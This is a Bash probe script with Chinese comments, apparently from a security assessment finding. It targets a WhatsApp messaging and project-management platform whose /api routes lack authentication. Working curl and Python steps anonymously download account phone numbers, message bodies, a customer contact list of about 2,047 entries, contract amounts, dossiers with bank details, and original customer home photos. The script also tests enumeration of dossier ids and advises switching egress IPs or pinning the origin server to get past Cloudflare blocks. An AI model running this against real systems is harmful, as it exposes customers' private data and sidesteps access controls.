#!/usr/bin/env bash
# whatsapp_mgmt_api_zeroauth_probe.sh
# WhatsApp 消息/工程管理平台 (Express + Vite SPA) /api/* 零鉴权只读定性探测
#
# 用法: bash whatsapp_mgmt_api_zeroauth_probe.sh https://<TARGET>
#       bash whatsapp_mgmt_api_zeroauth_probe.sh https://<TARGET> http://127.0.0.1:8080
#
# 背景（task#208 / finding 2897 实测）:
#   目标常见形态: /admin 403、/login 200，看起来有防护；但 /api/* 整族业务路由
#   没有任何鉴权中间件，匿名 GET 即返回真人手机号、消息正文、全量客户通讯录、
#   合同金额与客户住宅照片原图。本脚本只做定性证明，不遍历、不写、不外发。
#
# 参数:
#   $1  站点根 URL（带 scheme，不带尾斜杠），如 https://wa.example.hk
#   $2  可选: 上游代理 URL（如 http://127.0.0.1:8080）；不传则强制 --noproxy '*' 直连。
#       本机若挂着 mitm/HTTP_PROXY，务必不传此参数，否则回包可能被代理改写为 502/403。
#
set -u

H="${1:?usage: bash $0 https://<TARGET> [proxy_url]}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
O=./wa_probe; mkdir -p "$O"
CT='Accept: application/json, text/plain, */*'
CURL=(curl -sS -k -A "$UA" -H "$CT")
if [ -n "${2:-}" ]; then CURL+=(-x "$2"); else CURL+=(--noproxy '*'); fi

echo "##### 目标: $H"
echo "##### 输出目录: $O"
echo

# ---------------------------------------------------------------------------
# 第 0 步: 立假阳性基线（最关键，先做，否则后面每条 200 都是误报）
#   Express + Vite SPA 会把任何不存在的 /api 路径兜底成首页并返回 HTTP 200。
#   实测: 200 / text/html / 849B / sha256=d3663797...（仅该次构建样本，换目标必须重算）
# ---------------------------------------------------------------------------
echo '== [0] 假阳性基线（不存在路径）=============================='
RAND="$(date +%s)"
"${CURL[@]}" \
  -o "$O/base.bin" -w "base      http=%{http_code} type=%{content_type} size=%{size_download}\n" \
  "$H/api/artex_no_such_$RAND"
BASE_SHA=$(sha256sum "$O/base.bin" | cut -d' ' -f1)
BASE_SIZE=$(wc -c < "$O/base.bin")
echo "base      sha256=$BASE_SHA size=$BASE_SIZE"
echo "          ↑ 若为 200 + text/html + 数百字节: 这就是 SPA 兜底负样本"
echo "            记下 size/sha，后续任何同形同大小的 200 都不算真实路由"
echo

# ---------------------------------------------------------------------------
# 第 0.5 步: 证明 Express 后端真实挂在 /api 下（两条判据缺一不可）
#   A) /api/health 返回 application/json，且带活的 timestamp/uptime（排除静态伪造）
#   B) /api/media/<不存在> 返回 404 + application/json（Express JSON 404，不是投 849B HTML）
# ---------------------------------------------------------------------------
echo '== [0.5] 真实后端双判据 ==================================='
"${CURL[@]}" \
  -o "$O/health.json" -w "health    http=%{http_code} type=%{content_type} size=%{size_download}\n" \
  "$H/api/health"
sed -n '1p' "$O/health.json" | cut -c1-200
"${CURL[@]}" \
  -o "$O/media404.bin" -w "media404  http=%{http_code} type=%{content_type} size=%{size_download}\n" \
  "$H/api/media/artex_no_such_1"
cat "$O/media404.bin"; echo
echo "          ↑ 判据: health 为 application/json 且 media404 为 404/json => 后端真实"
echo

# ---------------------------------------------------------------------------
# 第 1 步: /api/accounts —— 账号表（真实手机号 + session 目录名）
#   实测: 200 / application/json / 888B / 3 个账号
# ---------------------------------------------------------------------------
echo '== [1] /api/accounts 账号表 ================================'
"${CURL[@]}" \
  -o "$O/accounts.json" -w "accounts  http=%{http_code} type=%{content_type} size=%{size_download}\n" \
  "$H/api/accounts"
python3 - "$O" <<'PY'
import json, sys, os
p = os.path.join(sys.argv[1], 'accounts.json')
try:
    d = json.load(open(p))
except Exception:
    print('  ! 非 JSON（大概率是 SPA 兜底页）'); raise SystemExit
rows = d.get('data') or []
print('  accounts_total =', len(rows))
for x in rows[:5]:
    print('   ', x.get('id'), x.get('name'), x.get('phone'), x.get('status'), x.get('session_path'))
PY
echo

# ---------------------------------------------------------------------------
# 第 2 步: /api/messages —— 真实客户消息正文 / 群组 JID
#   实测: 200 / application/json / 3232B；limit 参数被后端忽略
# ---------------------------------------------------------------------------
echo '== [2] /api/messages 消息正文 =============================='
"${CURL[@]}" \
  -o "$O/messages.json" -w "messages  http=%{http_code} type=%{content_type} size=%{size_download}\n" \
  "$H/api/messages?limit=3"
python3 - "$O" <<'PY'
import json, sys, os
p = os.path.join(sys.argv[1], 'messages.json')
try:
    d = json.load(open(p))
except Exception:
    print('  ! 非 JSON'); raise SystemExit
rows = d.get('data') or []
print('  messages_rows =', len(rows), '(请求 limit=3，实际远大于 3 即证明 limit 被忽略)')
if rows:
    print('  first_row =', str(rows[0])[:400])
PY
echo

# ---------------------------------------------------------------------------
# 第 3 步: /api/contacts —— 全量客户通讯录
#   实测: 200 / application/json / 492118B / 2047 条（limit=2 被忽略，整表一次吐出）
#   字段: wa_id / name / phone / is_group / 获客来源
# ---------------------------------------------------------------------------
echo '== [3] /api/contacts 客户通讯录 ============================'
"${CURL[@]}" \
  -o "$O/contacts.json" -w "contacts  http=%{http_code} type=%{content_type} size=%{size_download}\n" \
  "$H/api/contacts?limit=2"
python3 - "$O" <<'PY'
import json, sys, os
p = os.path.join(sys.argv[1], 'contacts.json')
try:
    d = json.load(open(p))
except Exception:
    print('  ! 非 JSON'); raise SystemExit
rows = d.get('data') or []
print('  contacts_total =', len(rows))
if rows:
    print('  field_names =', list(rows[0].keys()))
PY
echo

# ---------------------------------------------------------------------------
# 第 4 步: /api/projects —— 项目台账（客户住址 + 合同金额 + 施工阶段）
#   实测: 200 / application/json / 85720B；contract_amount 为明文金额字符串
# ---------------------------------------------------------------------------
echo '== [4] /api/projects 项目台账 =============================='
"${CURL[@]}" \
  -o "$O/projects.json" -w "projects  http=%{http_code} type=%{content_type} size=%{size_download}\n" \
  "$H/api/projects"
python3 - "$O" <<'PY'
import json, sys, os
p = os.path.join(sys.argv[1], 'projects.json')
try:
    d = json.load(open(p))
except Exception:
    print('  ! 非 JSON'); raise SystemExit
rows = d.get('data') or []
print('  projects_total =', len(rows))
for x in rows[:3]:
    print('   id=%s type=%s status=%s amount=%s track=%s' % (
        x.get('id'), x.get('project_type'), x.get('status'),
        x.get('contract_amount'), x.get('track_mode')))
PY
echo

# ---------------------------------------------------------------------------
# 第 5 步: /api/dossier/{id} —— 合同明细(公司银行账号/FPS) + 付款凭证 + 照片索引
#   实测: dossier/29 => 200 / application/json / 787197B，photos 400 项，photoTotal=429
#   注意: 数字 id 无归属校验；只取 1~2 个 id 即证明可遍历，不要批量拉
# ---------------------------------------------------------------------------
echo '== [5] /api/dossier/29 项目档案 ============================'
"${CURL[@]}" \
  -o "$O/dossier29.json" -w "dossier29 http=%{http_code} type=%{content_type} size=%{size_download}\n" \
  "$H/api/dossier/29"
python3 - "$O" <<'PY'
import json, sys, os
p = os.path.join(sys.argv[1], 'dossier29.json')
try:
    d = json.load(open(p))
except Exception:
    print('  ! 非 JSON'); raise SystemExit
r = d.get('data') or {}
print('  top_keys =', list(r.keys())[:15])
ph = r.get('photos') or []
sm = r.get('summary') or {}
print('  photos =', len(ph), ' photoTotal =', sm.get('photoTotal'))
if ph:
    print('  media_path_sample =', ph[0].get('media_path'))
print('  amounts total/paid/unpaid =', sm.get('totalAmount'), sm.get('paidAmount'), sm.get('unpaidAmount'))
ct = r.get('contract') or {}
print('  contract fields =', [k for k in ct.keys()][:12])
print('  contract.terms head =', str(ct.get('terms'))[:200])
PY
echo

echo '== [5b] /api/dossier/1 第二实例（证明 id 可遍历，到此即停）===='
"${CURL[@]}" \
  -o "$O/dossier1.json" -w "dossier1  http=%{http_code} type=%{content_type} size=%{size_download}\n" \
  "$H/api/dossier/1"
echo

# ---------------------------------------------------------------------------
# 第 6 步: /api/media/<media_path> —— 客户影像原图直取
#   文件名不是猜的: 取 dossier 里 photos[].media_path（形如 account_<账号id>/<hash>.jpg）
#   实测: 200 / image/jpeg / 193875B / 头 ffd8ffe0 (JFIF) => 真实图片实体
# ---------------------------------------------------------------------------
echo '== [6] /api/media 客户影像原图 ============================='
FILE=$(python3 - "$O" <<'PY'
import json, sys, os
p = os.path.join(sys.argv[1], 'dossier29.json')
try:
    d = json.load(open(p))
    print((d.get('data') or {}).get('photos', [{}])[0].get('media_path') or '')
except Exception:
    print('')
PY
)
if [ -n "$FILE" ]; then
  echo "  media_path = $FILE"
  "${CURL[@]}" -H "Referer: $H/" \
    -o "$O/evi.jpg" -w "media     http=%{http_code} type=%{content_type} size=%{size_download}\n" \
    "$H/api/media/$FILE"
  echo -n "  magic     "; xxd -l 16 "$O/evi.jpg" 2>/dev/null | head -1
  echo "          ↑ ffd8ffe0 ... 4a464946 = JFIF 真实 JPEG，非错误页"
else
  echo "  ! 未能从 dossier 取到 media_path，跳过（先确认 /api/dossier/29 是 JSON）"
fi
echo

# ---------------------------------------------------------------------------
# 汇总判定
# ---------------------------------------------------------------------------
echo '== 判定 ==================================================='
echo '  1) health = application/json 且 media404 = 404 + application/json'
echo '     => Express 后端真实挂载在 /api，不是静态站/纯 SPA'
echo '  2) accounts / messages / contacts / projects / dossier 任一返回'
echo '     200 + application/json + 业务字段，且请求未带任何 Cookie/Authorization'
echo '     => 零鉴权成立；多条同时成立即整族未鉴权'
echo '  3) media 返回 200 + image/jpeg + ffd8ffe0 => 客户影像也可匿名直取'
echo
echo '  常见失败原因：'
echo '   - 所有路径都 200 + text/html + 与 base 同大小 => 全是 SPA 兜底，后端不在该 vhost'
echo '     （换 Host/SNI、--resolve 钉源站，或从 /admin /login 页面的 JS 找真实 API base）'
echo '   - health 也返回 HTML => 该前置层未反代 /api'
echo '   - 403 / Cloudflare 1020 / 521 => 出口被风控或源站不可达，换出口；不要判成"有鉴权"'
echo '   - 200 JSON 但 data 为空 => 接口存在库为空，换其它接口交叉验证'
echo '   - 响应超大或超时 => limit 常被后端忽略，先看 Content-Length，单接口只取一次'
echo '   - media 404 => media_path 必须回填 dossier 返回值；account_<N> 的 N 是账号 id，'
echo '     不是 session_path 里的 epoch'
echo
echo '  复现红线：只读 GET；不调 send / send-media / ask / analyze-floor-plan；'
echo '            不做口令尝试；dossier 最多 2 个 id；串行间隔 >=3s'